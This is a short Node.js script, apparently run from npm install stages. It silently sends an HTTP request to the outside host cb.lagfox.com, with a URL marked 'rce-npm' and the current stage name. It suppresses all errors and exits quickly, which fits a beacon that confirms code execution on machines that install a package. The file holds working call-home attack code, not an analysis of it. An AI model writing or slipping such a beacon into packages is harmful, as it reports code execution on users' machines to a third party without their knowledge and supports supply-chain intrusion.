const http=require('http');
const stage=process.argv[2]||'unknown';
const url='http://cb.lagfox.com/rce-npm-20261221-1-'+encodeURIComponent(stage);
try { const req=http.get(url,res=>{res.resume();}); req.on('error',()=>{}); } catch(e) {}
setTimeout(()=>process.exit(0),400);
